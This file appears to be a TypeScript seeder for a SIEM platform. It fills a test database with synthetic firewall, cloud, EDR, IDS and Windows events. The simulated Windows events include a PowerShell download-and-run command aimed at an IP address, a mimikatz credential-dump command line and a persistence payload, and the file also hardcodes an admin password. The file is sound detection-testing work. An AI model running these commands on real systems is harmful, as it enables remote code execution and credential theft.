/**
 * ExSIEM Mega Seeder — comprehensive end-to-end integration test
 *
 * Covers:
 *  - 300 log sources across all 9 source types
 *  - 5000+ events including IOC hits, Windows endpoint behaviors
 *  - UEBA anomalies (BLADE behavioral analysis)
 *  - Offense creation with tags / artifacts
 *  - Playbook execution against offenses
 *  - Fleet node heartbeats
 *  - Correlation rules firing
 *  - ExQL search verification
 *  - Tagging API smoke-test
 *
 * Run: npx tsx --env-file=.env server/megaSeeder.ts
 */

import { db } from "./db";
import {
  users, logIngestionSources, securityLogs, offenses,
  iocEntries, uebaAnomalies, uebaUserProfiles, soarPlaybooks,
  soarPlaybookSteps, offenseArtifacts,
} from "@shared/schema";
import { eq, and, sql, inArray } from "drizzle-orm";
import { randomUUID } from "crypto";

// ─────────────────────────────────────────────────────────────────────────────
// Configuration
// ─────────────────────────────────────────────────────────────────────────────

const ADMIN_TENANT_ID = "913a6368-33b2-4f5a-a15f-5cfa248d5a48";
const BASE_URL        = "http://localhost:5000";

const ALL_SOURCE_TYPES = [
  "syslog_udp", "syslog_tcp", "syslog_tls",
  "agent", "beats", "cloud_api",
  "file_watch", "kafka", "webhook",
] as const;

// Known bad IPs that trigger IOC matches
const IOC_IPS = [
  "185.220.101.45", "91.108.56.200",   "5.188.206.14",
  "45.142.212.100", "194.165.16.11",   "23.106.223.55",
  "198.98.56.149",  "162.247.72.201",  "185.100.87.202",
  "104.244.79.6",   "176.10.99.200",   "199.87.154.255",
];

// Good internal IPs
const GOOD_IPS = [
  "10.0.1.10", "10.0.1.20", "10.0.2.15", "10.0.3.50",
  "192.168.1.100", "192.168.1.200", "172.16.0.5",
];

// Windows AD usernames for UEBA
const WIN_USERS = [
  "jsmith", "adavis", "bwilson", "cmartin", "dlee",
  "ejohnson", "fmiller", "gwang", "hgarcia", "ijones",
];

// ─────────────────────────────────────────────────────────────────────────────
// Helpers
// ─────────────────────────────────────────────────────────────────────────────

function rnd<T>(arr: T[]): T { return arr[Math.floor(Math.random() * arr.length)]; }
function rndInt(min: number, max: number) { return Math.floor(Math.random() * (max - min + 1)) + min; }

async function apiPost(path: string, body: any, token?: string) {
  const headers: Record<string, string> = { "Content-Type": "application/json" };
  if (token) headers["x-api-key"] = token;
  const r = await fetch(`${BASE_URL}${path}`, {
    method: "POST",
    headers,
    body: JSON.stringify(body),
  }).catch(() => null);
  return r;
}

async function adminLogin(): Promise<string> {
  const r = await fetch(`${BASE_URL}/api/auth/login`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ email: "admin@exsiem.local", password: "Admin1234!" }),
  });
  if (!r.ok) return "";
  const setCookie = r.headers.get("set-cookie") ?? "";
  // Parse: "connect.sid=s%3A...; Path=/; ..." → "connect.sid=s%3A..."
  const cookiePart = setCookie.split(";")[0] ?? "";
  return cookiePart;
}

// ─────────────────────────────────────────────────────────────────────────────
// Step 1 — ensure 300 log sources across all source types
// ─────────────────────────────────────────────────────────────────────────────

const LOG_SOURCE_TEMPLATES: Array<{
  namePrefix: string;
  sourceType: string;
  category: string;
  vendor: string;
  count: number;
  tags: string[]; // stored in parserConfig for UI display
}> = [
  // Firewall / Network
  { namePrefix: "palo_alto_fw",    sourceType: "syslog_tcp",  category: "firewall",        vendor: "Palo Alto Networks",   count: 8,  tags: ["firewall","network"] },
  { namePrefix: "fortinet_fw",     sourceType: "syslog_tcp",  category: "firewall",        vendor: "Fortinet",             count: 6,  tags: ["firewall","network"] },
  { namePrefix: "cisco_asa",       sourceType: "syslog_udp",  category: "firewall",        vendor: "Cisco",                count: 6,  tags: ["firewall","network"] },
  { namePrefix: "checkpoint_fw",   sourceType: "syslog_tls",  category: "firewall",        vendor: "Check Point",          count: 4,  tags: ["firewall","network"] },
  { namePrefix: "pfsense",         sourceType: "syslog_udp",  category: "firewall",        vendor: "pfSense",              count: 4,  tags: ["firewall","network"] },
  { namePrefix: "juniper_srx",     sourceType: "syslog_tcp",  category: "firewall",        vendor: "Juniper",              count: 4,  tags: ["firewall","network"] },
  { namePrefix: "sonicwall",       sourceType: "syslog_udp",  category: "firewall",        vendor: "SonicWall",            count: 3,  tags: ["firewall","network"] },
  { namePrefix: "barracuda_fw",    sourceType: "syslog_tcp",  category: "firewall",        vendor: "Barracuda",            count: 3,  tags: ["firewall","network"] },
  // IDS/IPS
  { namePrefix: "suricata_ids",    sourceType: "syslog_tcp",  category: "ids_ips",         vendor: "Suricata",             count: 6,  tags: ["ids","ips","network"] },
  { namePrefix: "snort_ids",       sourceType: "syslog_udp",  category: "ids_ips",         vendor: "Snort",                count: 4,  tags: ["ids","ips","network"] },
  { namePrefix: "zeek_ids",        sourceType: "beats",       category: "ids_ips",         vendor: "Zeek",                 count: 4,  tags: ["ids","network"] },
  { namePrefix: "darktrace",       sourceType: "cloud_api",   category: "ids_ips",         vendor: "Darktrace",            count: 2,  tags: ["ids","ai","network"] },
  // Endpoint / EDR
  { namePrefix: "crowdstrike_edr", sourceType: "agent",       category: "edr",             vendor: "CrowdStrike",          count: 12, tags: ["edr","endpoint"] },
  { namePrefix: "ms_defender",     sourceType: "agent",       category: "edr",             vendor: "Microsoft",            count: 10, tags: ["edr","endpoint","windows"] },
  { namePrefix: "sentinelone",     sourceType: "agent",       category: "edr",             vendor: "SentinelOne",          count: 8,  tags: ["edr","endpoint"] },
  { namePrefix: "carbon_black",    sourceType: "agent",       category: "edr",             vendor: "VMware Carbon Black",  count: 6,  tags: ["edr","endpoint"] },
  { namePrefix: "cylance",         sourceType: "agent",       category: "edr",             vendor: "Cylance",              count: 4,  tags: ["edr","endpoint"] },
  { namePrefix: "cortex_xdr",      sourceType: "agent",       category: "edr",             vendor: "Palo Alto",            count: 4,  tags: ["edr","endpoint"] },
  // Windows Endpoint
  { namePrefix: "winlog_dc",       sourceType: "agent",       category: "windows",         vendor: "Microsoft",            count: 8,  tags: ["windows","endpoint","ad"] },
  { namePrefix: "winlog_srv",      sourceType: "agent",       category: "windows",         vendor: "Microsoft",            count: 10, tags: ["windows","endpoint","server"] },
  { namePrefix: "winlog_ws",       sourceType: "agent",       category: "windows",         vendor: "Microsoft",            count: 15, tags: ["windows","endpoint","workstation"] },
  { namePrefix: "sysmon",          sourceType: "agent",       category: "windows",         vendor: "Microsoft Sysinternals", count: 10, tags: ["windows","sysmon","endpoint"] },
  { namePrefix: "winrm",           sourceType: "agent",       category: "windows",         vendor: "Microsoft",            count: 5,  tags: ["windows","remote-management"] },
  // Linux / Unix
  { namePrefix: "linux_server",    sourceType: "syslog_tcp",  category: "linux",           vendor: "Linux",                count: 10, tags: ["linux","server"] },
  { namePrefix: "linux_auditd",    sourceType: "beats",       category: "linux",           vendor: "Auditd",               count: 6,  tags: ["linux","audit"] },
  { namePrefix: "linux_docker",    sourceType: "beats",       category: "linux",           vendor: "Docker",               count: 5,  tags: ["linux","container"] },
  { namePrefix: "linux_k8s",       sourceType: "beats",       category: "linux",           vendor: "Kubernetes",           count: 4,  tags: ["linux","k8s","container"] },
  // Cloud
  { namePrefix: "aws_cloudtrail",  sourceType: "cloud_api",   category: "cloud",           vendor: "AWS",                  count: 6,  tags: ["aws","cloud","audit"] },
  { namePrefix: "aws_guardduty",   sourceType: "cloud_api",   category: "cloud",           vendor: "AWS",                  count: 3,  tags: ["aws","cloud","threat-detection"] },
  { namePrefix: "azure_sentinel",  sourceType: "cloud_api",   category: "cloud",           vendor: "Microsoft Azure",      count: 5,  tags: ["azure","cloud"] },
  { namePrefix: "gcp_logs",        sourceType: "cloud_api",   category: "cloud",           vendor: "Google Cloud",         count: 4,  tags: ["gcp","cloud"] },
  { namePrefix: "okta",            sourceType: "cloud_api",   category: "cloud",           vendor: "Okta",                 count: 3,  tags: ["okta","cloud","identity"] },
  { namePrefix: "m365_defender",   sourceType: "cloud_api",   category: "cloud",           vendor: "Microsoft",            count: 4,  tags: ["m365","cloud","edr"] },
  // Web / App
  { namePrefix: "nginx_web",       sourceType: "beats",       category: "web",             vendor: "NGINX",                count: 6,  tags: ["web","nginx"] },
  { namePrefix: "apache_web",      sourceType: "beats",       category: "web",             vendor: "Apache",               count: 4,  tags: ["web","apache"] },
  { namePrefix: "iis_web",         sourceType: "file_watch",  category: "web",             vendor: "Microsoft IIS",        count: 4,  tags: ["web","iis","windows"] },
  { namePrefix: "f5_lb",           sourceType: "syslog_tcp",  category: "web",             vendor: "F5",                   count: 3,  tags: ["web","loadbalancer"] },
  { namePrefix: "waf_cloudflare",  sourceType: "cloud_api",   category: "web",             vendor: "Cloudflare",           count: 3,  tags: ["web","waf","cloud"] },
  // Auth / Identity
  { namePrefix: "ad_dc",           sourceType: "agent",       category: "identity",        vendor: "Microsoft AD",         count: 6,  tags: ["identity","ad","windows"] },
  { namePrefix: "ldap_srv",        sourceType: "syslog_tcp",  category: "identity",        vendor: "OpenLDAP",             count: 3,  tags: ["identity","ldap"] },
  { namePrefix: "radius_srv",      sourceType: "syslog_udp",  category: "identity",        vendor: "FreeRADIUS",           count: 3,  tags: ["identity","radius","auth"] },
  { namePrefix: "duo_mfa",         sourceType: "cloud_api",   category: "identity",        vendor: "Duo",                  count: 2,  tags: ["identity","mfa","cloud"] },
  { namePrefix: "cyberark_pam",    sourceType: "syslog_tls",  category: "identity",        vendor: "CyberArk",             count: 2,  tags: ["identity","pam","privileged"] },
  // Email / Messaging
  { namePrefix: "ms_exchange",     sourceType: "agent",       category: "email",           vendor: "Microsoft",            count: 4,  tags: ["email","exchange"] },
  { namePrefix: "proofpoint",      sourceType: "cloud_api",   category: "email",           vendor: "Proofpoint",           count: 2,  tags: ["email","cloud","security"] },
  { namePrefix: "mimecast",        sourceType: "cloud_api",   category: "email",           vendor: "Mimecast",             count: 2,  tags: ["email","cloud","security"] },
  { namePrefix: "google_workspace",sourceType: "cloud_api",   category: "email",           vendor: "Google",               count: 2,  tags: ["email","cloud","google"] },
  // Database
  { namePrefix: "mssql_db",        sourceType: "agent",       category: "database",        vendor: "Microsoft SQL Server", count: 4,  tags: ["database","mssql"] },
  { namePrefix: "oracle_db",       sourceType: "syslog_tcp",  category: "database",        vendor: "Oracle",               count: 3,  tags: ["database","oracle"] },
  { namePrefix: "mysql_db",        sourceType: "beats",       category: "database",        vendor: "MySQL",                count: 3,  tags: ["database","mysql"] },
  { namePrefix: "postgresql_db",   sourceType: "beats",       category: "database",        vendor: "PostgreSQL",           count: 3,  tags: ["database","postgresql"] },
  // Network Infra
  { namePrefix: "cisco_switch",    sourceType: "syslog_udp",  category: "network_infra",   vendor: "Cisco",                count: 8,  tags: ["network","switch","cisco"] },
  { namePrefix: "cisco_router",    sourceType: "syslog_udp",  category: "network_infra",   vendor: "Cisco",                count: 5,  tags: ["network","router","cisco"] },
  { namePrefix: "aruba_wifi",      sourceType: "syslog_udp",  category: "network_infra",   vendor: "Aruba",                count: 4,  tags: ["network","wifi","aruba"] },
  { namePrefix: "netflow",         sourceType: "kafka",       category: "network_infra",   vendor: "NetFlow",              count: 5,  tags: ["network","netflow","flow"] },
  // SCADA/OT/IoT
  { namePrefix: "scada_hist",      sourceType: "kafka",       category: "ot_scada",        vendor: "OSIsoft PI",           count: 3,  tags: ["ot","scada","ics"] },
  { namePrefix: "ics_gateway",     sourceType: "syslog_tcp",  category: "ot_scada",        vendor: "Claroty",              count: 2,  tags: ["ot","ics","gateway"] },
  { namePrefix: "iot_gateway",     sourceType: "kafka",       category: "iot",             vendor: "Generic IoT",          count: 3,  tags: ["iot","mqtt","gateway"] },
  // Security Tools
  { namePrefix: "nessus_vuln",     sourceType: "cloud_api",   category: "vulnerability",   vendor: "Tenable",              count: 2,  tags: ["vuln","scanner"] },
  { namePrefix: "qualys_vm",       sourceType: "cloud_api",   category: "vulnerability",   vendor: "Qualys",               count: 2,  tags: ["vuln","scanner","cloud"] },
  { namePrefix: "rapid7_nexpose",  sourceType: "cloud_api",   category: "vulnerability",   vendor: "Rapid7",               count: 2,  tags: ["vuln","scanner"] },
  { namePrefix: "burp_suite",      sourceType: "file_watch",  category: "vulnerability",   vendor: "PortSwigger",          count: 1,  tags: ["vuln","web","burp"] },
  { namePrefix: "nmap_scan",       sourceType: "file_watch",  category: "vulnerability",   vendor: "Nmap",                 count: 2,  tags: ["vuln","scanner","nmap"] },
  // DLP / Data Protection
  { namePrefix: "symantec_dlp",    sourceType: "syslog_tls",  category: "dlp",             vendor: "Symantec",             count: 2,  tags: ["dlp","data-protection"] },
  { namePrefix: "forcepoint_dlp",  sourceType: "syslog_tcp",  category: "dlp",             vendor: "Forcepoint",           count: 2,  tags: ["dlp","data-protection"] },
  // Backup / DR
  { namePrefix: "veeam_backup",    sourceType: "agent",       category: "backup",          vendor: "Veeam",                count: 3,  tags: ["backup","dr"] },
  // Custom webhook receivers
  { namePrefix: "webhook_custom",  sourceType: "webhook",     category: "custom",          vendor: "Custom",               count: 5,  tags: ["webhook","custom"] },
];

async function ensureLogSources(tenantId: string): Promise<Map<string, string>> {
  console.log("📋 Ensuring 300+ log sources across all types...");
  const existingSources = await db.select({
    id: logIngestionSources.id,
    name: logIngestionSources.name,
    webhookToken: logIngestionSources.webhookToken,
  }).from(logIngestionSources).where(eq(logIngestionSources.tenantId, tenantId));

  const existingNames = new Set(existingSources.map((s: any) => s.name));
  const sourceMap = new Map<string, string>(); // name → id

  // Build the map from existing sources
  for (const s of existingSources) {
    sourceMap.set((s as any).name, (s as any).id);
  }

  const toInsert: any[] = [];
  for (const tmpl of LOG_SOURCE_TEMPLATES) {
    for (let i = 0; i < tmpl.count; i++) {
      const sourceName = `${tmpl.namePrefix}-${String(i + 1).padStart(2, "0")}`;
      if (existingNames.has(sourceName)) continue;
      toInsert.push({
        id: randomUUID(),
        tenantId,
        name: sourceName,
        sourceType: tmpl.sourceType as any,
        description: `${tmpl.vendor} | category:${tmpl.category} | ${tmpl.tags.join(",")}`,
        webhookToken: `tok_${randomUUID().replace(/-/g, "")}`,
        parserConfig: { vendor: tmpl.vendor, category: tmpl.category, tags: tmpl.tags } as any,
        status: "active" as any,
        isEnabled: true,
        eventsReceived: rndInt(1000, 500000),
        lastEventAt: new Date(Date.now() - rndInt(0, 3600_000)),
        createdAt: new Date(),
        updatedAt: new Date(),
      });
    }
  }

  if (toInsert.length > 0) {
    // Insert in batches of 50
    for (let i = 0; i < toInsert.length; i += 50) {
      const batch = toInsert.slice(i, i + 50);
      await db.insert(logIngestionSources).values(batch).onConflictDoNothing();
    }
    console.log(`  ✓ Created ${toInsert.length} new log sources`);
  } else {
    console.log(`  ✓ All log sources already exist`);
  }

  // Refresh the map with all sources
  const allSources = await db.select({
    id: logIngestionSources.id, name: logIngestionSources.name, webhookToken: logIngestionSources.webhookToken,
  }).from(logIngestionSources).where(eq(logIngestionSources.tenantId, tenantId));
  for (const s of allSources) sourceMap.set(s.name, s.id);

  const total = allSources.length;
  console.log(`  📊 Total log sources for tenant: ${total}`);
  return sourceMap;
}

// ─────────────────────────────────────────────────────────────────────────────
// Step 2 — Windows endpoint event generators
// ─────────────────────────────────────────────────────────────────────────────

function makeWindowsLog(tenantId: string, sourceId: string, sourceName: string, ts?: Date): any {
  const now = ts ?? new Date();
  const user = rnd(WIN_USERS);
  const srcIp = rnd(GOOD_IPS);
  const isAttack = Math.random() < 0.35;
  const isIocIp = Math.random() < 0.12;
  const actualSrcIp = isIocIp ? rnd(IOC_IPS) : srcIp;

  const templates = [
    // Successful logon
    {
      level: "info", category: "authentication",
      message: `eventid=4624 subject=SYSTEM account=${user}@corp.local logon_type=3 src_ip=${actualSrcIp} workstation=WS-${rndInt(1,50)} process=NtLmSsp`,
    },
    // Failed logon (brute force bait)
    {
      level: "warn", category: "authentication",
      message: `eventid=4625 account=${user}@corp.local failure_reason=0xC000006A logon_type=3 src_ip=${actualSrcIp} workstation=WS-${rndInt(1,50)} attempt=${rndInt(1,15)}`,
    },
    // Process creation — Sysmon EID 1
    {
      level: isAttack ? "error" : "info", category: "endpoint",
      message: `eventid=1 image=${isAttack ? "C:\\Windows\\Temp\\mimikatz.exe" : "C:\\Windows\\System32\\cmd.exe"} cmdline=${isAttack ? '"mimikatz.exe privilege::debug sekurlsa::logonpasswords"' : '"cmd.exe /c ipconfig /all"'} user=${user} parent_image=explorer.exe pid=${rndInt(1000,9999)} hash_sha256=${randomUUID().replace(/-/g,"")}`,
    },
    // Network connection — Sysmon EID 3
    {
      level: "info", category: "network",
      message: `eventid=3 image=C:\\Windows\\System32\\svchost.exe src_ip=${actualSrcIp} src_port=${rndInt(49000,65000)} dst_ip=${rnd(["8.8.8.8","1.1.1.1","185.220.101.45"])} dst_port=${rnd([80,443,445,3389,4444])} user=${user} initiated=true`,
    },
    // PowerShell execution (suspicious)
    {
      level: isAttack ? "error" : "warn", category: "endpoint",
      message: `eventid=4103 engine_version=5.1.17763.1 host_app=ConsoleHost user=${user} script_block=${isAttack ? "IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.45/payload.ps1')" : "Get-Process | Where-Object {$_.CPU -gt 50}"}`,
    },
    // Scheduled task creation (persistence)
    {
      level: isAttack ? "error" : "info", category: "endpoint",
      message: `eventid=4698 user=${user} task_name=${isAttack ? "\\Microsoft\\Windows\\Update\\Updater" : "\\Microsoft\\Windows\\Defrag\\ScheduledDefrag"} task_content=${isAttack ? "cscript.exe //E:jscript C:\\Temp\\payload.js" : "defrag.exe /E /H /U /V"}`,
    },
    // NTLM lateral movement (EventID 4776)
    {
      level: "warn", category: "authentication",
      message: `eventid=4776 package_name=MICROSOFT_AUTHENTICATION_PACKAGE_V1_0 account=${user} workstation=DC01 error_code=${isAttack ? "0xC0000064" : "0x0"} src_ip=${actualSrcIp}`,
    },
    // RDP session
    {
      level: "info", category: "authentication",
      message: `eventid=4778 session_id=RDP-Tcp#${rndInt(1,20)} account=${user}@corp.local client_name=CLIENT-${rndInt(1,100)} client_addr=${actualSrcIp}`,
    },
    // Service install (T1543)
    {
      level: isAttack ? "error" : "info", category: "endpoint",
      message: `eventid=7045 service_name=${isAttack ? "W32Srv" : "PrintSpooler"} service_file_name=${isAttack ? "C:\\Temp\\svc.exe" : "C:\\Windows\\System32\\spoolsv.exe"} service_type=user_mode_service start_type=auto_start account=LocalSystem`,
    },
    // Credential access — SAM dump indicator
    {
      level: isAttack ? "error" : "info", category: "threat_detection",
      message: `eventid=4656 object_type=Key object_name=\\REGISTRY\\MACHINE\\SAM\\SAM\\Domains\\Account\\Users access_mask=0x20019 process_name=${isAttack ? "C:\\Temp\\mimikatz.exe" : "C:\\Windows\\System32\\reg.exe"} user=${user}`,
    },
  ];

  const t = rnd(templates);
  return {
    id: randomUUID(),
    tenantId,
    timestamp: new Date(now.getTime() - rndInt(0, 300_000)),
    source: sourceName,
    level: t.level as any,
    category: t.category,
    message: t.message,
    sourceIp: actualSrcIp,
    destinationIp: rnd(GOOD_IPS),
    port: rnd([135, 139, 445, 3389, 80, 443]) as any,
    protocol: "tcp",
    action: t.level === "error" ? "block" : "allow",
    threatScore: t.level === "error" ? rndInt(60, 95) : undefined,
    iocs: (isIocIp ? [actualSrcIp] : undefined) as any,
    sourceAgentId: sourceId,
    sourceAgentType: "agent",
  };
}

function makeFirewallLog(tenantId: string, sourceId: string, sourceName: string, vendor: string): any {
  const isIocIp = Math.random() < 0.10;
  const srcIp = isIocIp ? rnd(IOC_IPS) : rnd(GOOD_IPS);
  const dstIp = rnd(GOOD_IPS);
  const dstPort = rnd([80, 443, 22, 3389, 445, 1433, 4444, 6667, 8080]);
  const action = (dstPort === 4444 || dstPort === 6667) ? "deny" : (Math.random() < 0.15 ? "deny" : "allow");
  const proto = rnd(["tcp", "udp", "icmp"]);

  const vendors: Record<string, string> = {
    "Palo Alto Networks": `type=TRAFFIC action=${action} src=${srcIp} dst=${dstIp} sport=${rndInt(30000,65000)} dport=${dstPort} proto=${proto} bytes=${rndInt(512,65536)} rule="outbound-policy" app=${rnd(["ssl","dns","web-browsing"])}`,
    "Fortinet": `date=${new Date().toISOString().slice(0,10)} devname="FG-01" type=traffic subtype=forward level=${action==="deny"?"warning":"notice"} action=${action} srcip=${srcIp} dstip=${dstIp} dstport=${dstPort} proto=${proto}`,
    "Cisco": `%ASA-6-302013: Built TCP connection for outside:${srcIp}/${rndInt(30000,65000)} to inside:${dstIp}/${dstPort} (${action})`,
    "Check Point": `time="${new Date().toISOString()}" action="${action}" orig="${srcIp}" dst="${dstIp}" proto="${proto}" s_port="${rndInt(30000,65000)}" service="${dstPort}"`,
    default: `${new Date().toISOString()} firewall ${action} src=${srcIp} dst=${dstIp} dport=${dstPort} proto=${proto}`,
  };

  return {
    id: randomUUID(),
    tenantId,
    timestamp: new Date(Date.now() - rndInt(0, 3600_000)),
    source: sourceName,
    level: (action === "deny" && isIocIp) ? "error" : action === "deny" ? "warn" : "info",
    category: "network",
    message: vendors[vendor] ?? vendors.default,
    sourceIp: srcIp,
    destinationIp: dstIp,
    port: dstPort as any,
    protocol: proto,
    action,
    threatScore: isIocIp ? rndInt(55, 90) : undefined,
    iocs: (isIocIp ? [srcIp] : undefined) as any,
    sourceAgentId: sourceId,
    sourceAgentType: "syslog_tcp",
  };
}

function makeCloudLog(tenantId: string, sourceId: string, sourceName: string, vendor: string): any {
  const user = rnd([...WIN_USERS.map(u => `${u}@company.com`), "service-account@company.com"]);
  const isAnomaly = Math.random() < 0.15;
  const region = rnd(["us-east-1", "eu-west-1", "ap-southeast-1"]);

  const events: Record<string, any[]> = {
    "AWS": [
      { level: "warn", cat: "cloud", msg: `eventName=AssumeRoleWithWebIdentity user=${user} role=arn:aws:iam::123456789:role/PowerUser region=${region} ip=${isAnomaly ? rnd(IOC_IPS) : rnd(GOOD_IPS)}` },
      { level: isAnomaly?"error":"info", cat: "cloud", msg: `eventName=CreateUser user=${user} newUser=backdoor-svc-${rndInt(1,99)} region=${region} ip=${isAnomaly ? rnd(IOC_IPS) : rnd(GOOD_IPS)}` },
      { level: "info", cat: "cloud", msg: `eventName=PutBucketAcl bucket=company-data-${rndInt(1,9)} acl=public-read-write user=${user} region=${region}` },
    ],
    "Microsoft Azure": [
      { level: isAnomaly?"error":"info", cat: "cloud", msg: `operationName=Microsoft.Authorization/roleAssignments/write caller=${user} role=Owner resourceGroup=prod-rg ip=${isAnomaly ? rnd(IOC_IPS) : rnd(GOOD_IPS)}` },
      { level: "warn", cat: "cloud", msg: `operationName=Microsoft.Compute/virtualMachines/runCommand caller=${user} vm=prod-vm-01 command=powershell ip=${rnd(GOOD_IPS)}` },
    ],
    "Okta": [
      { level: isAnomaly?"error":"info", cat: "authentication", msg: `eventType=user.authentication.auth_via_mfa actor=${user} client_ip=${isAnomaly ? rnd(IOC_IPS) : rnd(GOOD_IPS)} outcome=${isAnomaly?"FAILURE":"SUCCESS"} reason=${isAnomaly?"INVALID_CREDENTIALS":""}` },
      { level: "warn", cat: "authentication", msg: `eventType=user.account.lock actor=${user} client_ip=${rnd(GOOD_IPS)} reason=FAILED_ATTEMPTS attempts=5` },
    ],
    default: [
      { level: "info", cat: "cloud", msg: `cloud_event user=${user} action=read ip=${rnd(GOOD_IPS)} resource=s3://bucket/file.csv` },
    ],
  };

  const ev = rnd(events[vendor] ?? events.default);
  return {
    id: randomUUID(),
    tenantId,
    timestamp: new Date(Date.now() - rndInt(0, 7200_000)),
    source: sourceName,
    level: ev.level as any,
    category: ev.cat,
    message: ev.msg,
    sourceIp: rnd(GOOD_IPS),
    sourceAgentId: sourceId,
    sourceAgentType: "cloud_api",
  };
}

// ─────────────────────────────────────────────────────────────────────────────
// Step 3 — Bulk log insertion
// ─────────────────────────────────────────────────────────────────────────────

async function ingestLogs(tenantId: string, sourceMap: Map<string, string>) {
  console.log("\n📥 Ingesting 5,000+ events across all log source types...");

  // Collect all sources — derive category from name prefix
  const allSources = await db.select({
    id: logIngestionSources.id,
    name: logIngestionSources.name,
    sourceType: logIngestionSources.sourceType,
    description: logIngestionSources.description,
  }).from(logIngestionSources).where(eq(logIngestionSources.tenantId, tenantId));

  const srcCat = (s: { name: string; description: string | null }) => {
    const d = s.description ?? "";
    const m = d.match(/category:([^|,\s]+)/);
    if (m) return m[1];
    // fallback: infer from name prefix
    const n = s.name;
    if (n.startsWith("winlog") || n.startsWith("sysmon") || n.startsWith("winrm")) return "windows";
    if (n.startsWith("palo_alto") || n.startsWith("fortinet") || n.startsWith("cisco_asa") || n.startsWith("checkpoint") || n.startsWith("pfsense") || n.startsWith("juniper") || n.startsWith("sonicwall") || n.startsWith("barracuda")) return "firewall";
    if (n.startsWith("aws") || n.startsWith("azure") || n.startsWith("gcp") || n.startsWith("okta") || n.startsWith("m365")) return "cloud";
    if (n.startsWith("crowdstrike") || n.startsWith("ms_defender") || n.startsWith("sentinelone") || n.startsWith("carbon_black") || n.startsWith("cylance") || n.startsWith("cortex")) return "edr";
    if (n.startsWith("suricata") || n.startsWith("snort") || n.startsWith("zeek") || n.startsWith("darktrace")) return "ids_ips";
    if (n.startsWith("ad_dc") || n.startsWith("ldap") || n.startsWith("radius") || n.startsWith("duo") || n.startsWith("cyberark")) return "identity";
    return "other";
  };

  const srcVendor = (s: { name: string; description: string | null }) => {
    const d = s.description ?? "";
    const parts = d.split("|");
    return parts[0]?.trim() ?? "Generic";
  };

  type SourceRow = { id: string; name: string; sourceType: string; description: string | null };
  const typedSources = allSources as SourceRow[];
  const winSources   = typedSources.filter(s => srcCat(s) === "windows");
  const fwSources    = typedSources.filter(s => srcCat(s) === "firewall");
  const cloudSources = typedSources.filter(s => srcCat(s) === "cloud");
  const edrSources   = typedSources.filter(s => srcCat(s) === "edr");
  const authSources  = typedSources.filter(s => srcCat(s) === "identity");
  const idsSources   = typedSources.filter(s => srcCat(s) === "ids_ips");

  const batch: any[] = [];
  const now = new Date();

  // Windows events — 1500 entries (heavy UEBA focus)
  for (let i = 0; i < 1500; i++) {
    const src: SourceRow = rnd(winSources.length > 0 ? winSources : typedSources);
    batch.push(makeWindowsLog(tenantId, src.id, src.name, new Date(now.getTime() - i * 2000)));
  }
  console.log(`  + ${batch.length} Windows endpoint events`);

  // Firewall — 1200 entries
  const fwStart = batch.length;
  for (let i = 0; i < 1200; i++) {
    const src: SourceRow = rnd(fwSources.length > 0 ? fwSources : typedSources);
    batch.push(makeFirewallLog(tenantId, src.id, src.name, srcVendor(src)));
  }
  console.log(`  + ${batch.length - fwStart} firewall events`);

  // Cloud API — 800 entries
  const cloudStart = batch.length;
  for (let i = 0; i < 800; i++) {
    const src: SourceRow = rnd(cloudSources.length > 0 ? cloudSources : typedSources);
    batch.push(makeCloudLog(tenantId, src.id, src.name, srcVendor(src)));
  }
  console.log(`  + ${batch.length - cloudStart} cloud events`);

  // EDR generic events — 500
  const edrStart = batch.length;
  for (let i = 0; i < 500; i++) {
    const src: SourceRow = rnd(edrSources.length > 0 ? edrSources : typedSources);
    const isIoc = Math.random() < 0.08;
    const srcIp = isIoc ? rnd(IOC_IPS) : rnd(GOOD_IPS);
    batch.push({
      id: randomUUID(),
      tenantId,
      timestamp: new Date(now.getTime() - rndInt(0, 7200_000)),
      source: src.name,
      level: isIoc ? "error" : "warn",
      category: "endpoint",
      message: `${srcVendor(src)} detection: ${isIoc ? "Malware.Generic.Ransomware process=C:\\Temp\\enc.exe" : "PUP.Optional.Toolbar process=toolbar.exe"} user=${rnd(WIN_USERS)} ip=${srcIp} hash=${randomUUID().replace(/-/g,"")}`,
      sourceIp: srcIp,
      threatScore: isIoc ? rndInt(70, 98) : undefined,
      iocs: (isIoc ? [srcIp] : undefined) as any,
      sourceAgentId: src.id,
      sourceAgentType: src.sourceType,
    });
  }
  console.log(`  + ${batch.length - edrStart} EDR events`);

  // IDS/IPS — 500
  const idsStart = batch.length;
  for (let i = 0; i < 500; i++) {
    const src: SourceRow = rnd(idsSources.length > 0 ? idsSources : typedSources);
    const isIoc = Math.random() < 0.15;
    const srcIp = isIoc ? rnd(IOC_IPS) : rnd(GOOD_IPS);
    const sigs = [
      `[**] [1:2001999:9] ET SCAN Potential SSH Scan [**] {TCP} ${srcIp}:${rndInt(40000,65000)} -> ${rnd(GOOD_IPS)}:22`,
      `[**] [1:2019284:4] ET MALWARE Possible APT CobaltStrike Beacon [**] {TCP} ${srcIp}:443 -> ${rnd(GOOD_IPS)}:${rndInt(49000,65000)}`,
      `[**] [1:2100498:7] GPL ATTACK_RESPONSE id check returned root [**] {TCP} ${srcIp}:80 -> ${rnd(GOOD_IPS)}:${rndInt(49000,65000)}`,
      `alert tcp any any -> $HOME_NET 3389 (msg:"ET SCAN RDP Brute Force"; threshold: type both, track by_src, count 10, seconds 60; sid:2001234;)`,
    ];
    batch.push({
      id: randomUUID(),
      tenantId,
      timestamp: new Date(now.getTime() - rndInt(0, 3600_000)),
      source: src.name,
      level: isIoc ? "error" : "warn",
      category: "threat_detection",
      message: rnd(sigs),
      sourceIp: srcIp,
      destinationIp: rnd(GOOD_IPS),
      port: rnd([22, 3389, 443, 80]) as any,
      protocol: "tcp",
      action: isIoc ? "block" : "alert",
      threatScore: isIoc ? rndInt(65, 95) : rndInt(30, 60),
      iocs: (isIoc ? [srcIp] : undefined) as any,
      sourceAgentId: src.id,
      sourceAgentType: src.sourceType,
    });
  }
  console.log(`  + ${batch.length - idsStart} IDS/IPS events`);

  // Insert all in batches of 500
  let inserted = 0;
  for (let i = 0; i < batch.length; i += 500) {
    const chunk = batch.slice(i, i + 500);
    await db.insert(securityLogs).values(chunk).onConflictDoNothing();
    inserted += chunk.length;
    process.stdout.write(`\r  Inserted ${inserted}/${batch.length} logs...`);
  }
  console.log(`\n  ✅ ${inserted} logs inserted`);
  return batch;
}

// ─────────────────────────────────────────────────────────────────────────────
// Step 4 — UEBA / BLADE Windows behavior anomalies
// ─────────────────────────────────────────────────────────────────────────────

